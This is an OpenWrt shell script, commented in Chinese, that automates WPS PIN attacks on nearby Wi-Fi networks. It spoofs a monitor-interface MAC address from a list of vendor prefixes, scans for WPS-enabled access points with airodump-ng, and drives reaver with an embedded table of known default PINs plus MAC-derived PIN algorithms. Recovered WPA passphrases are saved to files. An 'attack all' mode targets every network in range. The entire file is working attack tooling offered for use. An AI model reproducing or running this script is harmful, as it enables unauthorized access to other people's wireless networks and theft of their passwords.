#!/bin/sh
# ============================================================
# reaver_v2609.sh —— OpenWrt WPS 秒PIN 脚本
# 8488 适配版 (192.168.99.1 XTR8488, SNAPSHOT r36271, mt7915e/mt798x, aarch64)
# 基于 reaver_v4.sh, 2026-09 重命名并统一版本号(v2609)
#
# 相对原版(2023)的关键改动:
#   1) shebang 改为 /bin/sh —— 这台机器只有 busybox ash, 没有 bash。
#   2) 监听接口改用 iw 手工创建原始 monitor 接口(hcxmon<n>), 不再用
#      uci 写 wireless + wifi reload 创建 —— 现代 OpenWrt/mac80211 不给
#      monitor 接口赋 uci macaddr, 旧方案按随机MAC找接口必落空。
#      这里按 phy 索引直接定位接口。
#   3) 只占用【空闲】射频(自动检测, 本机为 radio2/5G, disabled);
#      绝不触碰在用的 radio0(5G AP) 与 radio1(2.4G STA)。
#   4) 移除会破坏现有WiFi的动作: 不删 default_radio、不改 country、
#      不 DisabledWifi/EnabledWifi 在用的射频、不写 /etc/config/wireless。
#   5) 退出只删本次建的 hcxmon<n>, 系统零残留。
# ============================================================

# 颜色
red='\e[91m'; green='\e[92m'; yellow='\e[1;33m'; magenta='\e[95m'; cyan='\e[96m'; none='\e[0m'

Error()   { read -sp "$(echo -e "\n${red}$*${none}\n")"; }
Notifi()  { read -sp "$(echo -e "\n${green}$*${none}\n")"; }
PrintTrueInfo()  { echo -e "\n${yellow}$*${none}\n"; }
PrintFalseInfo() { echo -e "\n${red}$*${none}\n"; }

# 生成 MAC 地址文本
MacAddress() {
	[ ! -e /etc/config/scp ] && mkdir -p /etc/config/scp
	cat > /etc/config/scp/ap_mac.txt <<-'EOF'
	TP-LINK^BC:46:99
	CMCC^18:69:DA
	CMCC^50:5D:AC
	CMCC^98:00:6A
	CMCC^D0:59:95
	CMCC^9C:FE:A1
	TP-LINK^B8:F8:83
	TP-LINK^BC:46:99
	CMCC^88:D2:74
	CMCC^0C:6A:BC
	CMCC^8C:60:AD
	HONOR^34:71:46
	HUAWEI^14:77:40
	MERCURY^BC:54:FC
	TP-LINK^48:0E:EC
	TP-LINK^78:44:FD
	TP-LINK^80:EA:07
	TP-LINK^80:8F:1D
	MERCURY^C0:A5:DD
	Xiaomi^28:D1:27
	CMCC^24:CA:CB
	HUAWEI^10:E9:53
	TP-LINK^24:69:68
	TP-LINK^64:6E:97
	TP-LINK^50:BD:5F
	TP-LINK^60:3A:7C
	TP-LINK^F8:8C:21
	Tenda^C8:3A:35
	TP-LINK^BE:A6:15
	Xiaomi^28:6C:07
	TP-LINK^54:75:95
	TP-LINK^DC:FE:18
	MERCURY^1C:60:DE
	Xiaomi^9C:9D:7E
	HUAWEI^54:F2:94
	TP-LINK^B8:F8:83
	MERCURY^50:3A:A0
	Tenda^C8:3A:35
	TP-LINK^74:05:A5
	MERCURY^C0:61:18
	EOF
}

# 生成随机 MAC
GetMacName() {
	[ ! -e /etc/config/scp/ap_mac.txt ] && PrintFalseInfo "没有找到存放ap mac地址的文档" && exit
	get_mac_num=$(wc -l < /etc/config/scp/ap_mac.txt)
	num=0
	while :; do
		[ "${num}" = "100" ] && exit
		num=$((num+1))
		get_name_mac=$(sed -n "$(awk -v lineNum="$get_mac_num" 'BEGIN{srand();print int(rand() * 1000000 % lineNum +1)}')p" /etc/config/scp/ap_mac.txt)
		[ -z "${get_name_mac}" ] && continue
		host_name=$(echo "${get_name_mac}" | cut -d '^' -f 1)
		wlan_mac="$(echo "${get_name_mac}" | cut -d '^' -f 2)$(hexdump -n 3 -e '/1 ":%02x"' /dev/urandom)"
		[ -n "${host_name}" ] && [ -n "${wlan_mac}" ] && [ "$(echo "${wlan_mac}" | wc -L)" = "17" ] && break
	done
}

# [核心] 检测所有空闲射频: 收集到 IDLE_IDXS(空格分隔), 不提前返回
detect_idle_radio() {
	local r sec d busy idx
	IDLE_IDXS=
	for r in $(uci show wireless | grep '=wifi-device' | sed 's/wireless\.//; s/=.*//'); do
		idx=${r#radio}; busy=0
		for sec in $(uci show wireless | grep '=wifi-iface' | sed 's/wireless\.//; s/=.*//'); do
			[ "$(uci get wireless.${sec}.device 2>/dev/null)" = "${r}" ] || continue
			[ "$(uci get wireless.${sec}.disabled 2>/dev/null)" = "1" ] && continue
			busy=1; break
		done
		if [ "${busy}" = "0" ]; then
			for d in $(ls /sys/class/net 2>/dev/null); do
				case "${d}" in
					phy${idx}-*) busy=1; break ;;
					hcxmon*)     busy=1; break ;;
				esac
			done
		fi
		if [ "${busy}" = "0" ]; then
			IDLE_IDXS="${IDLE_IDXS} ${idx}"
		fi
	done
	IDLE_IDXS=$(echo "${IDLE_IDXS}" | sed 's/^ *//; s/ *$//')
	[ -n "${IDLE_IDXS}" ]
}

# 从空闲射频列表中选择一个: 多个则让用户选, 单个直接用
choose_idle_radio() {
	local n idx band
	n=0
	for idx in ${IDLE_IDXS}; do
		n=$((n+1))
		band=$(uci get wireless.radio${idx}.band 2>/dev/null)
		[ -z "${band}" ] && band="?"
		echo -e "${yellow}${n}. radio${idx} (phy${idx})  ${band}${none}"
	done
	if [ "${n}" = "1" ]; then
		IDLE_IDX=$(echo "${IDLE_IDXS}" | awk '{print $1}')
		return 0
	fi
	echo -en "${magenta}检测到 ${n} 个空闲射频, 请选择用哪个抓包【1-${n}】: ${none}"
	read sel_radio || { PrintFalseInfo "终端输入不可用(非交互运行)，退出"; exit; }
	[ -z "$(echo "${sel_radio}" | egrep "^[0-9]+$")" ] && { PrintFalseInfo "输入无效, 退出"; exit; }
	[ "${sel_radio}" -lt "1" ] || [ "${sel_radio}" -gt "${n}" ] && { PrintFalseInfo "输入超出范围, 退出"; exit; }
	IDLE_IDX=$(echo "${IDLE_IDXS}" | awk -v s="${sel_radio}" '{print $s}')
	return 0
}

# 用 iw 在空闲射频 idx 上创建原始监听接口 hcxmon<idx>
setup_raw_monitor() {
	local idx="$1"
	local iface="hcxmon${idx}"
	if [ -d /sys/class/net/${iface} ]; then
		iw dev ${iface} del >/dev/null 2>&1
	fi
	GetMacName
	monitor_mac="${wlan_mac}"
	if iw phy${idx} interface add ${iface} type monitor addr ${wlan_mac} >/dev/null 2>&1 \
	   && ip link set ${iface} up >/dev/null 2>&1 \
	   && [ -d /sys/class/net/${iface} ]; then
		monitor_driver="${iface}"
		echo -e "\n${yellow}监听接口创建完成: ${iface}  MAC:${wlan_mac}  热点名:${host_name}${none}\n"
		return 0
	fi
	iw dev ${iface} del >/dev/null 2>&1
	PrintFalseInfo "创建监听接口 ${iface}(phy${idx}) 失败"
	return 1
}

# 删除本次创建的监听接口 (iw 方式)
DeleteMonitor() {
	if [ -n "${monitor_driver}" ] && [ -d /sys/class/net/${monitor_driver} ]; then
		iw dev ${monitor_driver} del >/dev/null 2>&1
	fi
	for d in $(ls /sys/class/net 2>/dev/null); do
		case "${d}" in hcxmon*|phy*-mon*) iw dev "${d}" del >/dev/null 2>&1 ;; esac
	done
}

# 检测/清理历史残留监听接口
CheckMonitor() {
	local changed=0 d
	for d in $(ls /sys/class/net 2>/dev/null); do
		case "${d}" in
			hcxmon*|phy*-mon*)
				iw dev "${d}" del >/dev/null 2>&1 && changed=1 ;;
		esac
	done
	[ "${changed}" = "1" ] || PrintTrueInfo "监听接口清理完成"
}

# 关闭/启用网卡无线功能 —— 8488 适配版为保护在用的 radio0/radio1 一律空操作
DisabledWifi() { :; }
EnabledWifi()  { :; }

# 获取 wifi 相关信息(扫描 WPS 的 WiFi)
Get_Wifi_Info() {
	printf '\033[8;32;122t'
	PrintTrueInfo "正在扫描wps的WiFi，请等待20秒......"
	[ -f /tmp/wps.txt ] && rm /tmp/wps.txt
	[ -f /tmp/WPS_WS.txt ] && rm /tmp/WPS_WS.txt
	[ -f /tmp/test_wps*.csv ] && rm -f /tmp/test_wps*.csv
	[ -f /tmp/output*.csv ] && rm /tmp/output*.csv
	[ -f /tmp/_WPS_WS.txt ] && rm /tmp/_WPS_WS.txt
	[ -f /tmp/tmp_wps.txt ] && rm /tmp/tmp_wps.txt
	[ -f /tmp/test_wps_screen.txt ] && rm -f /tmp/test_wps_screen.txt
	[ -f /tmp/wps_bssid.txt ] && rm -f /tmp/wps_bssid.txt
	[ -f /tmp/_wps_list.txt ] && rm -f /tmp/_wps_list.txt

	# 扫描前确保无残留抓包进程(防止双开 = watchdog重启元凶)
	killall -9 airodump-ng 2>/dev/null
	sleep 1

	Stop_Scan_Wifi&
	# 由 chosen phy 的已启用信道生成 airodump 的 -c 参数(剔除 (disabled) 信道)
	idx=${monitor_driver#hcxmon}
	chanlist=$(iw phy${idx} info | grep -v '(disabled)' | sed -n 's/^\s*\* [0-9][0-9]*\.[0-9]* MHz \[\([0-9][0-9]*\)\].*$/\1/p' | tr '\n' ',' | sed 's/,$//')
	[ -z "${chanlist}" ] && chanlist="1-165"

	# 扫描: 屏幕输出(含WPS列)存文件, CSV(-w/-o csv)落盘供解析。
	# 注意: 非tty下 airodump-ng 会疯狂重绘(实测十几秒就几十MB), 扫描完只保留尾部一帧再用。
	airodump-ng --wps -c "${chanlist}" -w /tmp/test_wps -o csv ${monitor_driver} > /tmp/test_wps_screen.txt 2>/dev/null
	# 兜底: Stop_Scan_Wifi 的 20s TERM 后必须确认全死, 绝不留残留
	killall -9 airodump-ng 2>/dev/null
	sleep 1
	if [ -s /tmp/test_wps_screen.txt ]; then
		tail -c 262144 /tmp/test_wps_screen.txt > /tmp/_tws_tail.txt 2>/dev/null
		mv /tmp/_tws_tail.txt /tmp/test_wps_screen.txt
	fi

	# 1) WPS 能力 BSSID 集合: 屏幕行里出现 WPS 版本 2.0/1.0 的 AP
	grep -a -e '2\.0' -e '1\.0' /tmp/test_wps_screen.txt 2>/dev/null \
		| grep -ao '[0-9A-Fa-f][0-9A-Fa-f]:[0-9A-Fa-f][0-9A-Fa-f]:[0-9A-Fa-f][0-9A-Fa-f]:[0-9A-Fa-f][0-9A-Fa-f]:[0-9A-Fa-f][0-9A-Fa-f]:[0-9A-Fa-f][0-9A-Fa-f]' \
		| sort -u > /tmp/wps_bssid.txt

	# 2) CSV 全量 AP: BSSID|信道|信号|ESSID (列: 1/4/9/14)
	awk -F, 'NR>1 && NF>=14 && $1 ~ /:/ {gsub(/ /,"",$4); gsub(/ /,"",$9); print $1"|"$4"|"$9"|"$14}' /tmp/test_wps-01.csv 2>/dev/null > /tmp/_wps_list.txt

	# 3) 用 CSV 行组菜单, 只保留 WPS 集合内且有 ESSID 的 AP
	while IFS='|' read -r bssid chan pw essid; do
		[ -z "${bssid}" ] && continue
		[ -z "${essid}" ] && continue
		grep -q "^${bssid}$" /tmp/wps_bssid.txt 2>/dev/null || continue
		echo -e "\t${pw}\t${bssid}  ${chan}\t${essid}" >> /tmp/_WPS_WS.txt
	done < /tmp/_wps_list.txt

	# 4) 排序并编号
	sort -n -k 2 -t - /tmp/_WPS_WS.txt 2>/dev/null | awk '{print NR "" $0}' > /tmp/WPS_WS.txt
	sed -i '/^$/d' /tmp/WPS_WS.txt
	wifi_num=$(cat /tmp/WPS_WS.txt | wc -l)
	[ "${wifi_num}" = "0" ] && PrintFalseInfo "没有找到带有wps的WiFi" && return 1
}

# 停止扫描网络
Stop_Scan_Wifi() {
	{ sleep 20 && killall -2 airodump-ng; } &
}

# 默认 pin 码
[ ! -f /tmp/pins.txt ] && cat > /tmp/pins.txt <<'EOF'
00:01:38-35606543
00:05:CA-73851738
00:05:CA-76916144
00:0B:85-70066647
00:0C:F1-30447028
00:14:D1-26848185
00:18:02-16546615
00:18:E7-15537782
00:19:15-12345670
00:1A:2B-15624697
00:1A:2B-16495265
00:1A:2B-88478760
00:1D:19-66026402
00:1D:73-88420707
00:1D:7E-66026402
00:1D:CE-85560130
00:1F:A4-12345670
00:21:29-22310298
00:21:29-64637129
00:22:3F-48247818
00:24:01-97744757
00:24:17-31011193
00:25:9C-19805672
00:26:24-95374611
00:26:44-78202962
00:26:5A-76971464
00:26:5B-15488107
00:26:5B-36277216
00:26:5B-91514257
00:38:72-18836486
00:48:7A-15471628
00:4F:62-21207136
08:10:74-20956455
1A:0B:40-17068161
1C:7E:E5-22609298
1C:7E:E5-60418579
20:4E:7F-45197079
30:39:F2-16538061
30:39:F2-16702738
30:39:F2-18355604
30:39:F2-43297917
30:39:F2-73767053
30:39:F2-88202907
30:46:9A-19482417
30:46:9A-30592407
30:46:9A-95221021
34:08:04-36022656
34:08:04-93395274
38:72:C0-18836486
40:4A:03-11866428
50:67:F0-20064525
58:6D:8F-47158382
58:6D:8F-69382161
58:98:35-53890894
5C:33:8E-00764025
5C:33:8E-03015162
5C:33:8E-04581277
5C:33:8E-11765592
5C:33:8E-15986511
5C:33:8E-30414129
5C:33:8E-30999022
5C:33:8E-33685984
5C:33:8E-39657053
5C:33:8E-53842763
5C:33:8E-60387400
5C:33:8E-73968597
5C:33:8E-78614062
5C:33:8E-78963641
5C:33:8E-82848439
5C:33:8E-85776104
5C:33:8E-91345080
5C:35:3B-64874487
68:B6:FC-82380243
68:C0:6F-41719565
6A-C0-6F-41873281
72:23:3D-36228645
74:44:01-00446747
74:44:01-10052648
74:44:01-27615126
74:88:8B-16538061
74:88:8B-16702738
74:88:8B-18355604
74:88:8B-43297917
74:88:8B-73767053
74:88:8B-88202907
7C:4F:B5-72688656
7C:4F:B5-75332662
94:44:52-26023809
94:44:52-93645348
A0:21:87-92442559
A4:52:6F-16538061
A4:52:6F-16702738
A4:52:6F-18355604
A4:52:6F-43297917
A4:52:6F-73767053
A4:52:6F-88202907
C0:C1:C0-78985933
CO:3F:0E-25032918
D0:AE:EC-06235307
D0:AE:EC-12263813
D0:AE:EC-36831678
D0:AE:EC-43419012
D0:AE:EC-46275288
D0:AE:EC-49570724
D0:AE:EC-58441640
D0:AE:EC-67791088
D0:AE:EC-76871559
DC:0B:1A-16538061
DC:0B:1A-16702738
DC:0B:1A-18355604
DC:0B:1A-19756967
DC:0B:1A-43297917
DC:0B:1A-73767053
DC:0B:1A-88202907
E0:8F:EC-00235211
E0:CB:4E-62987523
F4:3E:61-12345670
F4:3E:61-47158382
F4:3E:61-69382161
F4:EC:38-03419724
F4:EC:38-04898702
F4:EC:38-05884889
F4:EC:38-09165847
F4:EC:38-11288879
F4:EC:38-18674095
F4:EC:38-19634173
F4:EC:38-23380622
F4:EC:38-26599625
F4:EC:38-42768777
F4:EC:38-44947477
F4:EC:38-51660567
F4:EC:38-52594809
F4:EC:38-67971862
F4:EC:38-72344071
F4:EC:38-91726681
F4:EC:38-95048147
EOF

# DÍGITO DE CONTROL
CalcularCheckSum() {
	ACCUM=0
	ACCUM=`expr $ACCUM '+' 3 '*' '(' '(' $PIN '/' 10000000 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 1 '*' '(' '(' $PIN '/' 1000000 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 3 '*' '(' '(' $PIN '/' 100000 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 1 '*' '(' '(' $PIN '/' 10000 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 3 '*' '(' '(' $PIN '/' 1000 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 1 '*' '(' '(' $PIN '/' 100 ')' '%' 10 ')'`
	ACCUM=`expr $ACCUM '+' 3 '*' '(' '(' $PIN '/' 10 ')' '%' 10 ')'`
	DIGIT=`expr $ACCUM '%' 10`
	CHECKSUM=`expr '(' 10 '-' $DIGIT ')' '%' 10`
	PIN=`expr $PIN '+' $CHECKSUM`
	PIN=`printf '%08d' $PIN`
}

# 根据 WiFi 的 mac 计算 PIN
CalcularPin() {
	BSSID_INICIO=$(echo $BSSID | cut -d ":" -f1,2,3)
	BSSID_FINAL=$(echo $BSSID | cut -d ':' -f4-)
	MAC=$(echo $BSSID_FINAL | tr -d ':')
	MAC_DECIMAL=$(printf '%d' 0x$MAC)
	STRING=`expr '(' $MAC_DECIMAL '%' 10000000 ')'`
	PIN=`expr 10 '*' $STRING`
	CalcularCheckSum; PINWPS1=$PIN
	STRING2=`expr $STRING '+' 8`; PIN=`expr 10 '*' $STRING2`; CalcularCheckSum
	PINWPS2=$PIN; STRING3=`expr $STRING '+' 14`; PIN=`expr 10 '*' $STRING3`
	CalcularCheckSum; PINWPS3=$PIN
	if [ ! -z "$(echo $ESSID | egrep '^FTE-[[:xdigit:]]{4}[[:blank:]]*$')" ]; then
		FINESSID=$(echo $ESSID | cut -d '-' -f2)
		CUARTO_PAR=$(echo $BSSID_FINAL | cut -d ':' -f1 | tr -d ':')
		MACESSID=$(echo $CUARTO_PAR$FINESSID)
		CONVERTEDMACESSID=$(printf '%d' 0x$MACESSID)
		RAIZ=`expr '(' $CONVERTEDMACESSID '%' 10000000 ')'`
		STRING4=`expr $RAIZ '+' 7`; PIN=`expr 10 '*' $STRING4`; CalcularCheckSum
	else
		case $BSSID_INICIO in
		04:C0:6F | 20:2B:C1 | 28:5F:DB | 80:B6:86 | 84:A8:E4 | B4:74:9F | BC:76:70 | CC:96:A0 | F8:3D:FF)
			echo $PINWPS1; echo $PINWPS2; PIN=$PINWPS3 ;;
		*)
			PIN=$PINWPS1;;
		esac
	fi
	PrintTrueInfo "尝试pin值：$PIN"
}

# 清理内存
CleanMem() {
	echo 1 > /proc/sys/vm/drop_caches; echo 2 > /proc/sys/vm/drop_caches; echo 3 > /proc/sys/vm/drop_caches
}

# 检测是否再次 pin
TestAgenPin() {
	[ "${PIN}" != "12345670" ] && { AgenPin=1; PIN=12345670; return 0; } || { AgenPin=; PIN=; return 1; }
}

# 检测 pin 网络情况
CheckPinInfo() {
	ret_str=
	[ -f /tmp/${Bsid}.wps ] && rm /tmp/${Bsid}.wps
	KillSofteware; TestAgenPin; [ $? = 0 ] && { ret_str=2; return; }
	clear; { [ "${count_num}" = "${circulate_num}" ] && echo -e "\n\n${yellow}* * * ${Esid} 网络没有希望了，尝试其它的网络吧* * *${none}\n"; }
	[ "${select_num}" != "a" ] && { [ "${count_num}" = "${circulate_num}" ] && { Notifi "回车后继续pin"; ret_str=1; }; } || return 0
}

# 删除临时文件
Delete_WPC() { rm -f ./*.wpc >/dev/null 2>&1; }

# 秒 pin WiFi
Attack_Wifi() {
	BSSID=${Bsid}; ESSID=${Esid}
	head_BSSID=$(echo ${BSSID} | cut -d : -f 1-3)
	if [ -z "${PIN}" ]; then
		if [ -f /tmp/pins.txt ]; then
			get_pin=$(cat /tmp/pins.txt | grep ${head_BSSID})
			if [ ! -z "${get_pin}" ]; then
				PIN=$(echo ${get_pin} | cut -d - -f 2)
				PrintTrueInfo "尝试pin值：$PIN"
			else
				CalcularPin
			fi
		else
			CalcularPin
		fi
	else
		PrintTrueInfo "尝试pin值：$PIN"
	fi
	{ reaver -n -l61 -i ${monitor_driver} -p ${PIN} -b $Bsid -c $Chanel -S -N -d0 -t5 -vv | tee /tmp/${Bsid}.wps; }&
	RE_ID=$!
	AgenPin=; ret_str=; line_num=1
	while :; do
		if [ ! -z ${AgenPin} ]; then
			PrintTrueInfo "尝试pin值：$PIN"
			{ reaver -n -l61 -i ${monitor_driver} -p ${PIN} -b $Bsid -c $Chanel -S -N -d0 -t5 -vv | tee /tmp/${Bsid}.wps; }&
			RE_ID=$!; AgenPin=
		fi
		if [ -f /tmp/${Bsid}.wps ]; then
			PINES=`cat /tmp/${Bsid}.wps | grep -e "Trying pin" -e "Probando pin" | sort -u | wc -l`
			PINES_b=`cat /tmp/${Bsid}.wps | grep -e "Trying pin" -e "Probando pin" | wc -l`
			error_a=`cat /tmp/${Bsid}.wps | grep 'Failed to associaten' | wc -l`
			wps_line_num=$(cat /tmp/${Bsid}.wps | wc -l)
			if [ ! -z "$(cat /tmp/${Bsid}.wps | grep 'WPA PSK')" ]; then
				passwd_str="$(cat /tmp/${Bsid}.wps | grep 'WPA PSK' | cut -d : -f 2 | sed "s/'//g")"
				pin_str="$(cat /tmp/${Bsid}.wps | grep 'WPS PIN' | cut -d : -f 2 | sed "s/'//g")"
				clear; echo -e "\n\n${yellow}* * * ${Esid} 成功ping出密码* * *${none}\n"
				echo -e "\n${yellow}pin值：${pin_str}${none}"; echo -e "\n${yellow}密码 ：${passwd_str}${none}"; echo -e "\n${yellow}MAC地址 ：${Bsid}${none}\n\n"
				[[ -f /tmp/all_passwd.txt && -n "$(grep "${Bsid}" /tmp/all_passwd.txt 2>/dev/null)" ]] && passwd_path="/tmp/pin_passwd.txt" || passwd_path="/tmp/pin_passwd.txt /tmp/all_passwd.txt"
				echo -e "\n\n* * * ${Esid} 成功ping出密码* * *\npin值：${pin_str}\n密码 ：${passwd_str}\nMAC地址：${Bsid}" | tee -a ${passwd_path} >/dev/null 2>&1
				if [ "${select_num}" != "a" ]; then
					Notifi "请记录好pin出来的密码，回车后继续pin"; [ -f /tmp/${Bsid}.wps ] && rm /tmp/${Bsid}.wps
				fi
				return 3
			elif [ ! -z "$(echo ${wps_line_num} | egrep '^[345]$')" ]; then
				[ "${line_num}" = "5" ] && { CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break; }
				line_num=$((line_num+1))
			elif [ "$(cat /tmp/${Bsid}.wps | wc -l)" -ge "150" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "$(cat /tmp/${Bsid}.wps | grep 'Failed to recover WPA key' | wc -l)" = "1" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "$(cat /tmp/${Bsid}.wps | grep 'WARNING: Detected' | wc -l)" = "1" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "$(cat /tmp/${Bsid}.wps | grep 'Sending authentication request' | wc -l)" = "5" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "$(cat /tmp/${Bsid}.wps | grep -e "0x02" -e "0x03" -e "0x04")" != "" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "$(cat /tmp/${Bsid}.wps | grep 'Sending EAPOL START request' | wc -l)" = "4" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			elif [ "${PINES_b}" -ge "2" ] && [ "${PINES}" = "1" ]; then
				CheckPinInfo; { [ "$ret_str" = "1" ] && return 0; }; { [ "$ret_str" = "2" ] && continue; }; break
			fi
		fi
		read -t 1 -n 1 selct_q
		if [ "$?" = "0" ]; then
			if [ "${select_num}" = "a" ]; then
				KillSofteware; clear
				[ -f /tmp/pin_passwd.txt ] && { PrintTrueInfo "pin出来的密码，请记录好："; cat /tmp/pin_passwd.txt; Notifi "回车后退出"; return 5; }
			else
				PrintTrueInfo "正在退出. . ."; KillSofteware
			fi
			rm /tmp/*.wps; return 5
		fi
	done
}

# 菜单
Menu() {
	while :; do
		[ -f /tmp/pin_passwd.txt ] && rm /tmp/pin_passwd.txt
		PIN=
		[ ! -e /tmp/WPS_WS.txt ] && PrintFalseInfo "没有找到WPS_WS.txt文档" && return 1
		KillSofteware; clear; echo -e "${yellow}No.\tPower\tBSSID\t\tChannel\tESSID${none}"
		cat /tmp/WPS_WS.txt
		echo ""
		echo -en "${magenta}请选择要Pin的WiFi序列号【1-${wifi_num}】，重新扫描【s】，全部pin【a】，退出【q】，列出pin出来的密码【t】\n指定pin码【WiFi序列号空格pin码】如：1 12345678。\n可指定每个WiFi pin几次，不设置默认pin两次，设置方法如：1 3 或者a 3 \n请按提示输入：${none}"
		read select_nums || { PrintFalseInfo "终端输入不可用(非交互运行)，退出"; exit; }
		[ -z "${select_nums}" ] && Error "输入为空，重新输入一下" && continue
		select_num=$(echo "${select_nums}" | awk '{print $1}')
		if [ "${select_num}" = "s" ]; then
			Get_Wifi_Info; continue
		elif [ "${select_num}" = "q" ]; then
			DeleteMonitor; KillSofteware; Delete_WPC; exit
		elif [ "${select_num}" = "a" ]; then
			echo -e "\n\n已选择pin所有网络\n"
		elif [ "${select_num}" = "t" ]; then
			if [ -f /tmp/all_passwd.txt ] && [ -n "$(cat /tmp/all_passwd.txt 2>/dev/null)" ]; then
				PrintTrueInfo "pin出来的密码，请记录好："; cat /tmp/all_passwd.txt; Notifi "回车后返回菜单"; continue
			else
				Notifi "没有找到pin出来的密码，回车后返回菜单"; continue
			fi
		elif [ -n "$(echo ${select_num} | egrep '[a-zA-Z]')" ]; then
			Error "输入的内容没有定义功能，请按照提示输入"; continue
		elif [ "$(echo "${select_nums}" | awk '{print NF}')" = '2' ] && [ "$(echo "${select_nums}" | awk '{print $2}' | wc -c)" = '9' ]; then
			PIN="$(echo "${select_nums}" | awk '{print $2}')"
			[[ -z "$(echo "${PIN}" | egrep "^[0-9]{8}$")" ]] && { Error "输入的WiFi序列或者pin码不正确，请按照提示输入"; continue; }
			break
		elif [ "${select_num}" -gt "${wifi_num}" ] || [ "${select_num}" -lt "0" ]; then
			Error "输入的数值超出范围，请按照提示输入"; continue
		elif [ -z "$(echo "${select_num}" | egrep "^[0-9]+$")" ]; then
			Error "输入的数值不正确，请按照提示输入"; continue
		fi
		circulate_num="$(echo "${select_nums}" | awk '{print $2}')"
		if [ -n "${circulate_num}" ]; then
			[ -z "$(echo "${circulate_num}" | egrep "^[0-9]+$")" ] && Error "输入的循环次数不对，不是纯数字" && continue
			[ "${circulate_num}" -gt "15" ] || [ "${circulate_num}" -lt "0" ] && Error "输入的循环次数不要太大，把控在15次以内就行" && continue
		fi
		break
	done
	circulate_num="${circulate_num:-2}"
	count=1
	while :; do
		if [ "${select_num}" = "a" ]; then
			Bsid="$(cat /tmp/WPS_WS.txt | sed -n "${count}p" | awk '{print $3}')"
			Chanel="$(cat /tmp/WPS_WS.txt | sed -n "${count}p" | awk '{print $4}')"
			Esid="$(cat /tmp/WPS_WS.txt | sed -n ${count}p | awk '{print $5}')"
			[ -z ${Bsid} ] && break
			CleanMem; PrintTrueInfo "已选择【${count} - ${Esid}】"; sleep 3; count=$((count+1))
		else
			Bsid="$(cat /tmp/WPS_WS.txt | sed -n "${select_num}p" | awk '{print $3}')"
			Chanel="$(cat /tmp/WPS_WS.txt | sed -n "${select_num}p" | awk '{print $4}')"
			Esid="$(cat /tmp/WPS_WS.txt | sed -n ${select_num}p | awk '{print $5}')"
			[ -z ${Bsid} ] && continue
			PrintTrueInfo "已选择【${Esid}】"; sleep 1
		fi
		count_num=1; while [ "${count_num}" -le "${circulate_num}" ]; do
			PrintTrueInfo "正在尝试pin第 ${count_num} 次"; sleep 2; Attack_Wifi
			case $? in
				"3") break;;
				"5") return 0;;
			esac
			count_num=$((count_num+1))
		done
		[ "${select_num}" != "a" ] && break
	done
	if [ "${select_num}" = "a" ]; then
		KillSofteware; clear
		if [ -f /tmp/pin_passwd.txt ]; then
			PrintTrueInfo "pin出来的密码，请记录好。可以多尝试几遍或许能多pin出一些密码："; cat /tmp/pin_passwd.txt
		else
			PrintTrueInfo "没有pin出来密码，可以多尝试几遍或许能pin出一些密码"
		fi
		Notifi "回车后继续"; return 0
	fi
}

# 终止程序
KillSofteware() {
	killall -9 wash >/dev/null 2>&1; killall -9 reaver >/dev/null 2>&1; [ ! -z ${RE_ID} ] && kill -TERM ${RE_ID} >/dev/null 2>&1
}

# 检测抓包脚本依赖软件是否存在
CheckSoftware() {
	command -v aircrack-ng >/dev/null 2>&1 || { Error "系统中没有找到抓包工具aircrack-ng请先安装"; exit; }
	command -v reaver >/dev/null 2>&1 || { Error "没有找到reaver工具，请安装后再执行此脚本"; exit; }
}

# 主要程序 ===============================================>
Delete_WPC
CheckSoftware
CheckMonitor
[ ! -e /etc/config/scp/ap_mac.txt ] && MacAddress

# 自动选空闲射频: 确保只用 idle 的 phy, 不碰在用的射频
if ! detect_idle_radio; then
	PrintFalseInfo "没有任何空闲射频, 为不影响你现有的WiFi, 脚本拒绝使用在用射频, 退出"
	exit 0
fi
echo -e "\n${yellow}检测到空闲射频:${none}"
choose_idle_radio
echo -e "\n${yellow}选用空闲射频: radio${IDLE_IDX} (phy${IDLE_IDX})${none}"

if ! setup_raw_monitor "${IDLE_IDX}"; then
	PrintFalseInfo "监听接口创建失败, 退出"
	DeleteMonitor
	exit 1
fi

# 陷阱: 退出/中断时删除本次监听接口
CLEANING=0
cleanup_on_exit() {
	[ "${CLEANING}" = "0" ] && { CLEANING=1; DeleteMonitor; KillSofteware; Delete_WPC; CleanMem; }
}
trap "CLEANING=1; DeleteMonitor; KillSofteware; Delete_WPC; CleanMem; exit 130" INT TERM HUP
trap "cleanup_on_exit" EXIT

Get_Wifi_Info
while :; do
	Menu
	[ $? != 0 ] && { DeleteMonitor; KillSofteware; exit; }
done
# <==================================================
